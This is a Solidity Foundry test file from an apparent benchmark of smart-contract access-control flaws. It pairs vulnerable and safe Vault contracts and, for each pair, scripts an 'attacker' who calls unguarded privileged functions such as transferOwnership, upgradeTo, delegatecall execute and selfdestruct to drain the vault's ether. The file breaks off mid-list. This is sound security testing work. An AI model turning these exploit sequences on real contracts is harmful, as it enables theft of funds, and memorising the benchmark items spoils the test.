// SPDX-License-Identifier: MIT
pragma solidity 0.8.19;

import "./Helpers.sol";
import {Vault as VB11_17} from "../../src/pairs/B1_1/B11_17_vul.sol";
import {Vault as SB11_17} from "../../src/pairs/B1_1/B11_17_safe.sol";
import {Vault as VB11_18} from "../../src/pairs/B1_1/B11_18_vul.sol";
import {Vault as SB11_18} from "../../src/pairs/B1_1/B11_18_safe.sol";
import {Vault as VB11_19} from "../../src/pairs/B1_1/B11_19_vul.sol";
import {Vault as SB11_19} from "../../src/pairs/B1_1/B11_19_safe.sol";
import {Vault as VB11_20} from "../../src/pairs/B1_1/B11_20_vul.sol";
import {Vault as SB11_20} from "../../src/pairs/B1_1/B11_20_safe.sol";
import {Vault as VB11_21} from "../../src/pairs/B1_1/B11_21_vul.sol";
import {Vault as SB11_21} from "../../src/pairs/B1_1/B11_21_safe.sol";
import {Vault as VB11_22} from "../../src/pairs/B1_1/B11_22_vul.sol";
import {Vault as SB11_22} from "../../src/pairs/B1_1/B11_22_safe.sol";
import {Vault as VB11_23} from "../../src/pairs/B1_1/B11_23_vul.sol";
import {Vault as SB11_23} from "../../src/pairs/B1_1/B11_23_safe.sol";
import {Vault as VB11_24} from "../../src/pairs/B1_1/B11_24_vul.sol";
import {Vault as SB11_24} from "../../src/pairs/B1_1/B11_24_safe.sol";
import {Vault as VB11_25} from "../../src/pairs/B1_1/B11_25_vul.sol";
import {Vault as SB11_25} from "../../src/pairs/B1_1/B11_25_safe.sol";
import {Vault as VB11_26} from "../../src/pairs/B1_1/B11_26_vul.sol";
import {Vault as SB11_26} from "../../src/pairs/B1_1/B11_26_safe.sol";
import {Vault as VB11_27} from "../../src/pairs/B1_1/B11_27_vul.sol";
import {Vault as SB11_27} from "../../src/pairs/B1_1/B11_27_safe.sol";
import {Vault as VB11_28} from "../../src/pairs/B1_1/B11_28_vul.sol";
import {Vault as SB11_28} from "../../src/pairs/B1_1/B11_28_safe.sol";
import {Vault as VB12_16} from "../../src/pairs/B1_2/B12_16_vul.sol";
import {Vault as SB12_16} from "../../src/pairs/B1_2/B12_16_safe.sol";
import {Vault as VB12_17} from "../../src/pairs/B1_2/B12_17_vul.sol";
import {Vault as SB12_17} from "../../src/pairs/B1_2/B12_17_safe.sol";
import {Vault as VB12_18} from "../../src/pairs/B1_2/B12_18_vul.sol";
import {Vault as SB12_18} from "../../src/pairs/B1_2/B12_18_safe.sol";
import {Vault as VB12_19} from "../../src/pairs/B1_2/B12_19_vul.sol";
import {Vault as SB12_19} from "../../src/pairs/B1_2/B12_19_safe.sol";
import {Vault as VB12_20} from "../../src/pairs/B1_2/B12_20_vul.sol";
import {Vault as SB12_20} from "../../src/pairs/B1_2/B12_20_safe.sol";
import {Vault as VB12_21} from "../../src/pairs/B1_2/B12_21_vul.sol";
import {Vault as SB12_21} from "../../src/pairs/B1_2/B12_21_safe.sol";
import {Vault as VB12_22} from "../../src/pairs/B1_2/B12_22_vul.sol";
import {Vault as SB12_22} from "../../src/pairs/B1_2/B12_22_safe.sol";
import {Vault as VB12_23} from "../../src/pairs/B1_2/B12_23_vul.sol";
import {Vault as SB12_23} from "../../src/pairs/B1_2/B12_23_safe.sol";
import {Vault as VB12_24} from "../../src/pairs/B1_2/B12_24_vul.sol";
import {Vault as SB12_24} from "../../src/pairs/B1_2/B12_24_safe.sol";
import {Vault as VB12_25} from "../../src/pairs/B1_2/B12_25_vul.sol";
import {Vault as SB12_25} from "../../src/pairs/B1_2/B12_25_safe.sol";
import {Vault as VB12_26} from "../../src/pairs/B1_2/B12_26_vul.sol";
import {Vault as SB12_26} from "../../src/pairs/B1_2/B12_26_safe.sol";
import {Vault as VB12_27} from "../../src/pairs/B1_2/B12_27_vul.sol";
import {Vault as SB12_27} from "../../src/pairs/B1_2/B12_27_safe.sol";
import {Vault as VB11_29} from "../../src/pairs/B1_1/B11_29_vul.sol";
import {Vault as SB11_29} from "../../src/pairs/B1_1/B11_29_safe.sol";
import {Vault as VB11_30} from "../../src/pairs/B1_1/B11_30_vul.sol";
import {Vault as SB11_30} from "../../src/pairs/B1_1/B11_30_safe.sol";
import {Vault as VB11_31} from "../../src/pairs/B1_1/B11_31_vul.sol";
import {Vault as SB11_31} from "../../src/pairs/B1_1/B11_31_safe.sol";
import {Vault as VB11_32} from "../../src/pairs/B1_1/B11_32_vul.sol";
import {Vault as SB11_32} from "../../src/pairs/B1_1/B11_32_safe.sol";
import {Vault as VB11_33} from "../../src/pairs/B1_1/B11_33_vul.sol";
import {Vault as SB11_33} from "../../src/pairs/B1_1/B11_33_safe.sol";
import {Vault as VB11_34} from "../../src/pairs/B1_1/B11_34_vul.sol";
import {Vault as SB11_34} from "../../src/pairs/B1_1/B11_34_safe.sol";
import {Vault as VB11_35} from "../../src/pairs/B1_1/B11_35_vul.sol";
import {Vault as SB11_35} from "../../src/pairs/B1_1/B11_35_safe.sol";
import {Vault as VB11_36} from "../../src/pairs/B1_1/B11_36_vul.sol";
import {Vault as SB11_36} from "../../src/pairs/B1_1/B11_36_safe.sol";
import {Vault as VB11_37} from "../../src/pairs/B1_1/B11_37_vul.sol";
import {Vault as SB11_37} from "../../src/pairs/B1_1/B11_37_safe.sol";
import {Vault as VB12_28} from "../../src/pairs/B1_2/B12_28_vul.sol";
import {Vault as SB12_28} from "../../src/pairs/B1_2/B12_28_safe.sol";
import {Vault as VB12_29} from "../../src/pairs/B1_2/B12_29_vul.sol";
import {Vault as SB12_29} from "../../src/pairs/B1_2/B12_29_safe.sol";
import {Vault as VB12_30} from "../../src/pairs/B1_2/B12_30_vul.sol";
import {Vault as SB12_30} from "../../src/pairs/B1_2/B12_30_safe.sol";
import {Vault as VB12_31} from "../../src/pairs/B1_2/B12_31_vul.sol";
import {Vault as SB12_31} from "../../src/pairs/B1_2/B12_31_safe.sol";
import {Vault as VB12_32} from "../../src/pairs/B1_2/B12_32_vul.sol";
import {Vault as SB12_32} from "../../src/pairs/B1_2/B12_32_safe.sol";
import {Vault as VB12_33} from "../../src/pairs/B1_2/B12_33_vul.sol";
import {Vault as SB12_33} from "../../src/pairs/B1_2/B12_33_safe.sol";
import {Vault as VB12_34} from "../../src/pairs/B1_2/B12_34_vul.sol";
import {Vault as SB12_34} from "../../src/pairs/B1_2/B12_34_safe.sol";
import {Vault as VB12_35} from "../../src/pairs/B1_2/B12_35_vul.sol";
import {Vault as SB12_35} from "../../src/pairs/B1_2/B12_35_safe.sol";
import {Vault as VB12_36} from "../../src/pairs/B1_2/B12_36_vul.sol";
import {Vault as SB12_36} from "../../src/pairs/B1_2/B12_36_safe.sol";
import {Vault as VB12_37} from "../../src/pairs/B1_2/B12_37_vul.sol";
import {Vault as SB12_37} from "../../src/pairs/B1_2/B12_37_safe.sol";
import {Vault as VB12_38} from "../../src/pairs/B1_2/B12_38_vul.sol";
import {Vault as SB12_38} from "../../src/pairs/B1_2/B12_38_safe.sol";
import {Vault as VB12_39} from "../../src/pairs/B1_2/B12_39_vul.sol";
import {Vault as SB12_39} from "../../src/pairs/B1_2/B12_39_safe.sol";

interface IT {
    function owner() external view returns (address);
    function treasury() external view returns (address);
    function setTreasury(address) external;
    function deposit() external payable;
    function paused() external view returns (bool);
    function implementation() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function roles(bytes32, address) external view returns (bool);
    function OPERATOR_ROLE() external view returns (bytes32);
    function transferOwnership(address) external;
    function grantOperator(address) external;
    function setFee(uint256) external;
    function withdraw(address payable, uint256) external;
    function pay(address, uint256) external;
    function mint(address, uint256) external;
    function burn(address, uint256) external;
    function upgradeTo(address) external;
    function pause() external;
    function unpause() external;
    function close(address payable) external;
    function execute(address, bytes calldata) external;
}
interface IOnBehalf { function deposit() external payable; function withdraw(address, address payable, uint256) external; }

contract Authority {
    address public immutable allowed;
    constructor(address a) { allowed = a; }
    function isAuthorized(address account) external view returns (bool) { return account == allowed; }
}

// Controlled subsets (generate_axes.py). Each pair: exploit and legitimate use on both versions.
// On B.1.2 vulnerable versions the authorized path is itself the inverted check, so their
// legitimate-use test checks the unprivileged functionality (funding the contract) instead.
contract AxesTest is ACTest {
    address internal carol = makeAddr("carol");   // the operator of the composite mechanism
    function _call(address t, bytes memory d) internal returns (bool ok) { (ok,) = t.call(d); }
    function _fund(address t) internal { vm.deal(bob, 1 ether); vm.prank(bob); (bool ok,) = t.call{value: 1 ether}(""); assertTrue(ok); }
    // ---- B11_17 (B.1.1, op axis: ownership) ----
    function _dB11_17vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_17{value: 3 ether}()); }
    function _dB11_17safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_17{value: 3 ether}()); }
    function _aB11_17(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("transferOwnership(address)", attacker)) && _call(t, abi.encodeWithSignature("sweep(address)", attacker)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_17(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).transferOwnership(bob); assertEq(IT(t).owner(), bob); vm.stopPrank(); }
    function test_B11_17_exploit_vul() public { assertTrue(_aB11_17(_dB11_17vul())); }
    function test_B11_17_exploit_safe() public { assertFalse(_aB11_17(_dB11_17safe())); }
    function test_B11_17_legit_vul() public { _lB11_17(_dB11_17vul()); }
    function test_B11_17_legit_safe() public { _lB11_17(_dB11_17safe()); }
    // ---- B11_18 (B.1.1, op axis: role management) ----
    function _dB11_18vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_18{value: 3 ether}()); }
    function _dB11_18safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_18{value: 3 ether}()); }
    function _aB11_18(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("grantOperator(address)", attacker)) && _call(t, abi.encodeWithSignature("payout(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_18(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).grantOperator(bob); assertTrue(IT(t).roles(IT(t).OPERATOR_ROLE(), bob)); vm.stopPrank(); }
    function test_B11_18_exploit_vul() public { assertTrue(_aB11_18(_dB11_18vul())); }
    function test_B11_18_exploit_safe() public { assertFalse(_aB11_18(_dB11_18safe())); }
    function test_B11_18_legit_vul() public { _lB11_18(_dB11_18vul()); }
    function test_B11_18_legit_safe() public { _lB11_18(_dB11_18safe()); }
    // ---- B11_19 (B.1.1, op axis: state write) ----
    function _dB11_19vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_19{value: 3 ether}()); }
    function _dB11_19safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_19{value: 3 ether}()); }
    function _aB11_19(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("setTreasury(address)", attacker)) && _call(t, abi.encodeWithSignature("collect()")); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_19(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).setTreasury(bob); assertEq(IT(t).treasury(), bob); vm.stopPrank(); }
    function test_B11_19_exploit_vul() public { assertTrue(_aB11_19(_dB11_19vul())); }
    function test_B11_19_exploit_safe() public { assertFalse(_aB11_19(_dB11_19safe())); }
    function test_B11_19_legit_vul() public { _lB11_19(_dB11_19vul()); }
    function test_B11_19_legit_safe() public { _lB11_19(_dB11_19safe()); }
    // ---- B11_20 (B.1.1, op axis: transfer/send) ----
    function _dB11_20vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_20{value: 3 ether}()); }
    function _dB11_20safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_20{value: 3 ether}()); }
    function _aB11_20(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_20(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_20_exploit_vul() public { assertTrue(_aB11_20(_dB11_20vul())); }
    function test_B11_20_exploit_safe() public { assertFalse(_aB11_20(_dB11_20safe())); }
    function test_B11_20_legit_vul() public { _lB11_20(_dB11_20vul()); }
    function test_B11_20_legit_safe() public { _lB11_20(_dB11_20safe()); }
    // ---- B11_21 (B.1.1, op axis: call with value) ----
    function _dB11_21vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_21{value: 3 ether}()); }
    function _dB11_21safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_21{value: 3 ether}()); }
    function _aB11_21(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("pay(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_21(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).pay(bob, 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B11_21_exploit_vul() public { assertTrue(_aB11_21(_dB11_21vul())); }
    function test_B11_21_exploit_safe() public { assertFalse(_aB11_21(_dB11_21safe())); }
    function test_B11_21_legit_vul() public { _lB11_21(_dB11_21vul()); }
    function test_B11_21_legit_safe() public { _lB11_21(_dB11_21safe()); }
    // ---- B11_22 (B.1.1, op axis: mint) ----
    function _dB11_22vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_22{value: 3 ether}()); }
    function _dB11_22safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_22{value: 3 ether}()); }
    function _aB11_22(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("mint(address,uint256)", attacker, 3 ether)) && _call(t, abi.encodeWithSignature("redeem(uint256)", 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_22(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).mint(bob, 5); assertEq(IT(t).balanceOf(bob), 5); vm.stopPrank(); }
    function test_B11_22_exploit_vul() public { assertTrue(_aB11_22(_dB11_22vul())); }
    function test_B11_22_exploit_safe() public { assertFalse(_aB11_22(_dB11_22safe())); }
    function test_B11_22_legit_vul() public { _lB11_22(_dB11_22vul()); }
    function test_B11_22_legit_safe() public { _lB11_22(_dB11_22safe()); }
    // ---- B11_23 (B.1.1, op axis: burn) ----
    function _dB11_23vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_23{value: 3 ether}()); }
    function _dB11_23safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_23{value: 3 ether}()); }
    function _aB11_23(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); vm.stopPrank(); vm.deal(bob, 1 ether); vm.prank(bob); IT(t).deposit{value: 1 ether}(); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("burn(address,uint256)", bob, 1 ether)); ok = ok && IT(t).balanceOf(bob) == 0; vm.stopPrank(); h; }
    function _lB11_23(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); vm.stopPrank(); vm.deal(bob, 1 ether); vm.prank(bob); IT(t).deposit{value: 1 ether}(); vm.startPrank(alice); IT(t).burn(bob, 10); assertEq(IT(t).balanceOf(bob), 1 ether - 10); vm.stopPrank(); }
    function test_B11_23_exploit_vul() public { assertTrue(_aB11_23(_dB11_23vul())); }
    function test_B11_23_exploit_safe() public { assertFalse(_aB11_23(_dB11_23safe())); }
    function test_B11_23_legit_vul() public { _lB11_23(_dB11_23vul()); }
    function test_B11_23_legit_safe() public { _lB11_23(_dB11_23safe()); }
    // ---- B11_24 (B.1.1, op axis: upgrade) ----
    function _dB11_24vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_24{value: 3 ether}()); }
    function _dB11_24safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_24{value: 3 ether}()); }
    function _aB11_24(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("upgradeTo(address)", h)) && _call(t, abi.encodeWithSignature("drain(address)", attacker)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_24(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).upgradeTo(h); assertEq(IT(t).implementation(), h); vm.stopPrank(); }
    function test_B11_24_exploit_vul() public { assertTrue(_aB11_24(_dB11_24vul())); }
    function test_B11_24_exploit_safe() public { assertFalse(_aB11_24(_dB11_24safe())); }
    function test_B11_24_legit_vul() public { _lB11_24(_dB11_24vul()); }
    function test_B11_24_legit_safe() public { _lB11_24(_dB11_24safe()); }
    // ---- B11_25 (B.1.1, op axis: pause) ----
    function _dB11_25vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_25{value: 3 ether}()); }
    function _dB11_25safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_25{value: 3 ether}()); }
    function _aB11_25(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); vm.stopPrank(); vm.deal(bob, 1 ether); vm.prank(bob); IT(t).deposit{value: 1 ether}(); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("pause()")); vm.stopPrank(); vm.prank(bob); (bool w,) = t.call(abi.encodeWithSignature("withdrawDeposit(uint256)", 1 ether)); ok = ok && !w; vm.startPrank(attacker); vm.stopPrank(); h; }
    function _lB11_25(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).pause(); assertTrue(IT(t).paused()); vm.stopPrank(); }
    function test_B11_25_exploit_vul() public { assertTrue(_aB11_25(_dB11_25vul())); }
    function test_B11_25_exploit_safe() public { assertFalse(_aB11_25(_dB11_25safe())); }
    function test_B11_25_legit_vul() public { _lB11_25(_dB11_25vul()); }
    function test_B11_25_legit_safe() public { _lB11_25(_dB11_25safe()); }
    // ---- B11_26 (B.1.1, op axis: unpause) ----
    function _dB11_26vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_26{value: 3 ether}()); }
    function _dB11_26safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_26{value: 3 ether}()); }
    function _aB11_26(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("unpause()")); ok = ok && !IT(t).paused(); vm.stopPrank(); h; }
    function _lB11_26(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).unpause(); assertFalse(IT(t).paused()); vm.stopPrank(); }
    function test_B11_26_exploit_vul() public { assertTrue(_aB11_26(_dB11_26vul())); }
    function test_B11_26_exploit_safe() public { assertFalse(_aB11_26(_dB11_26safe())); }
    function test_B11_26_legit_vul() public { _lB11_26(_dB11_26vul()); }
    function test_B11_26_legit_safe() public { _lB11_26(_dB11_26safe()); }
    // ---- B11_27 (B.1.1, op axis: selfdestruct) ----
    function _dB11_27vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_27{value: 3 ether}()); }
    function _dB11_27safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_27{value: 3 ether}()); }
    function _aB11_27(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("close(address)", attacker)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_27(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).close(payable(bob)); assertEq(bob.balance, 3 ether); vm.stopPrank(); }
    function test_B11_27_exploit_vul() public { assertTrue(_aB11_27(_dB11_27vul())); }
    function test_B11_27_exploit_safe() public { assertFalse(_aB11_27(_dB11_27safe())); }
    function test_B11_27_legit_vul() public { _lB11_27(_dB11_27vul()); }
    function test_B11_27_legit_safe() public { _lB11_27(_dB11_27safe()); }
    // ---- B11_28 (B.1.1, op axis: delegatecall) ----
    function _dB11_28vul() internal returns (address t) { vm.prank(alice); t = address(new VB11_28{value: 3 ether}()); }
    function _dB11_28safe() internal returns (address t) { vm.prank(alice); t = address(new SB11_28{value: 3 ether}()); }
    function _aB11_28(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("execute(address,bytes)", h, abi.encodeWithSignature("drain(address)", attacker))); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB11_28(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).execute(h, abi.encodeWithSignature("drain(address)", bob)); assertEq(bob.balance, 3 ether); vm.stopPrank(); }
    function test_B11_28_exploit_vul() public { assertTrue(_aB11_28(_dB11_28vul())); }
    function test_B11_28_exploit_safe() public { assertFalse(_aB11_28(_dB11_28safe())); }
    function test_B11_28_legit_vul() public { _lB11_28(_dB11_28vul()); }
    function test_B11_28_legit_safe() public { _lB11_28(_dB11_28safe()); }
    // ---- B12_16 (B.1.2, op axis: ownership) ----
    function _dB12_16vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_16{value: 3 ether}()); }
    function _dB12_16safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_16{value: 3 ether}()); }
    function _aB12_16(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("transferOwnership(address)", attacker)) && _call(t, abi.encodeWithSignature("sweep(address)", attacker)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_16(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).transferOwnership(bob); assertEq(IT(t).owner(), bob); vm.stopPrank(); }
    function test_B12_16_exploit_vul() public { assertTrue(_aB12_16(_dB12_16vul())); }
    function test_B12_16_exploit_safe() public { assertFalse(_aB12_16(_dB12_16safe())); }
    function test_B12_16_legit_vul() public { _fund(_dB12_16vul()); }
    function test_B12_16_legit_safe() public { _lB12_16(_dB12_16safe()); }
    // ---- B12_17 (B.1.2, op axis: role management) ----
    function _dB12_17vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_17{value: 3 ether}()); }
    function _dB12_17safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_17{value: 3 ether}()); }
    function _aB12_17(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("grantOperator(address)", attacker)) && _call(t, abi.encodeWithSignature("payout(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_17(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).grantOperator(bob); assertTrue(IT(t).roles(IT(t).OPERATOR_ROLE(), bob)); vm.stopPrank(); }
    function test_B12_17_exploit_vul() public { assertTrue(_aB12_17(_dB12_17vul())); }
    function test_B12_17_exploit_safe() public { assertFalse(_aB12_17(_dB12_17safe())); }
    function test_B12_17_legit_vul() public { _fund(_dB12_17vul()); }
    function test_B12_17_legit_safe() public { _lB12_17(_dB12_17safe()); }
    // ---- B12_18 (B.1.2, op axis: state write) ----
    function _dB12_18vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_18{value: 3 ether}()); }
    function _dB12_18safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_18{value: 3 ether}()); }
    function _aB12_18(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("setTreasury(address)", attacker)) && _call(t, abi.encodeWithSignature("collect()")); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_18(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).setTreasury(bob); assertEq(IT(t).treasury(), bob); vm.stopPrank(); }
    function test_B12_18_exploit_vul() public { assertTrue(_aB12_18(_dB12_18vul())); }
    function test_B12_18_exploit_safe() public { assertFalse(_aB12_18(_dB12_18safe())); }
    function test_B12_18_legit_vul() public { _fund(_dB12_18vul()); }
    function test_B12_18_legit_safe() public { _lB12_18(_dB12_18safe()); }
    // ---- B12_19 (B.1.2, op axis: transfer/send) ----
    function _dB12_19vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_19{value: 3 ether}()); }
    function _dB12_19safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_19{value: 3 ether}()); }
    function _aB12_19(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("withdraw(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_19(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).withdraw(payable(bob), 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_19_exploit_vul() public { assertTrue(_aB12_19(_dB12_19vul())); }
    function test_B12_19_exploit_safe() public { assertFalse(_aB12_19(_dB12_19safe())); }
    function test_B12_19_legit_vul() public { _fund(_dB12_19vul()); }
    function test_B12_19_legit_safe() public { _lB12_19(_dB12_19safe()); }
    // ---- B12_20 (B.1.2, op axis: call with value) ----
    function _dB12_20vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_20{value: 3 ether}()); }
    function _dB12_20safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_20{value: 3 ether}()); }
    function _aB12_20(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("pay(address,uint256)", attacker, 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_20(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).pay(bob, 1 ether); assertEq(bob.balance, 1 ether); vm.stopPrank(); }
    function test_B12_20_exploit_vul() public { assertTrue(_aB12_20(_dB12_20vul())); }
    function test_B12_20_exploit_safe() public { assertFalse(_aB12_20(_dB12_20safe())); }
    function test_B12_20_legit_vul() public { _fund(_dB12_20vul()); }
    function test_B12_20_legit_safe() public { _lB12_20(_dB12_20safe()); }
    // ---- B12_21 (B.1.2, op axis: mint) ----
    function _dB12_21vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_21{value: 3 ether}()); }
    function _dB12_21safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_21{value: 3 ether}()); }
    function _aB12_21(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("mint(address,uint256)", attacker, 3 ether)) && _call(t, abi.encodeWithSignature("redeem(uint256)", 3 ether)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_21(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).mint(bob, 5); assertEq(IT(t).balanceOf(bob), 5); vm.stopPrank(); }
    function test_B12_21_exploit_vul() public { assertTrue(_aB12_21(_dB12_21vul())); }
    function test_B12_21_exploit_safe() public { assertFalse(_aB12_21(_dB12_21safe())); }
    function test_B12_21_legit_vul() public { _fund(_dB12_21vul()); }
    function test_B12_21_legit_safe() public { _lB12_21(_dB12_21safe()); }
    // ---- B12_22 (B.1.2, op axis: burn) ----
    function _dB12_22vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_22{value: 3 ether}()); }
    function _dB12_22safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_22{value: 3 ether}()); }
    function _aB12_22(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); vm.stopPrank(); vm.deal(bob, 1 ether); vm.prank(bob); IT(t).deposit{value: 1 ether}(); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("burn(address,uint256)", bob, 1 ether)); ok = ok && IT(t).balanceOf(bob) == 0; vm.stopPrank(); h; }
    function _lB12_22(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); vm.stopPrank(); vm.deal(bob, 1 ether); vm.prank(bob); IT(t).deposit{value: 1 ether}(); vm.startPrank(alice); IT(t).burn(bob, 10); assertEq(IT(t).balanceOf(bob), 1 ether - 10); vm.stopPrank(); }
    function test_B12_22_exploit_vul() public { assertTrue(_aB12_22(_dB12_22vul())); }
    function test_B12_22_exploit_safe() public { assertFalse(_aB12_22(_dB12_22safe())); }
    function test_B12_22_legit_vul() public { _fund(_dB12_22vul()); }
    function test_B12_22_legit_safe() public { _lB12_22(_dB12_22safe()); }
    // ---- B12_23 (B.1.2, op axis: upgrade) ----
    function _dB12_23vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_23{value: 3 ether}()); }
    function _dB12_23safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_23{value: 3 ether}()); }
    function _aB12_23(address t) internal returns (bool ok) { address h = address(new Hijack()); vm.startPrank(attacker); ok = _call(t, abi.encodeWithSignature("upgradeTo(address)", h)) && _call(t, abi.encodeWithSignature("drain(address)", attacker)); ok = ok && attacker.balance == 3 ether; vm.stopPrank(); h; }
    function _lB12_23(address t) internal { address h = address(new Hijack()); h; vm.startPrank(alice); IT(t).upgradeTo(h); assertEq(IT(t).implementation(), h); vm.stopPrank(); }
    function test_B12_23_exploit_vul() public { assertTrue(_aB12_23(_dB12_23vul())); }
    function test_B12_23_exploit_safe() public { assertFalse(_aB12_23(_dB12_23safe())); }
    function test_B12_23_legit_vul() public { _fund(_dB12_23vul()); }
    function test_B12_23_legit_safe() public { _lB12_23(_dB12_23safe()); }
    // ---- B12_24 (B.1.2, op axis: pause) ----
    function _dB12_24vul() internal returns (address t) { vm.prank(alice); t = address(new VB12_24{value: 3 ether}()); }
    function _dB12_24safe() internal returns (address t) { vm.prank(alice); t = address(new SB12_24{value: 3 ether}()); }
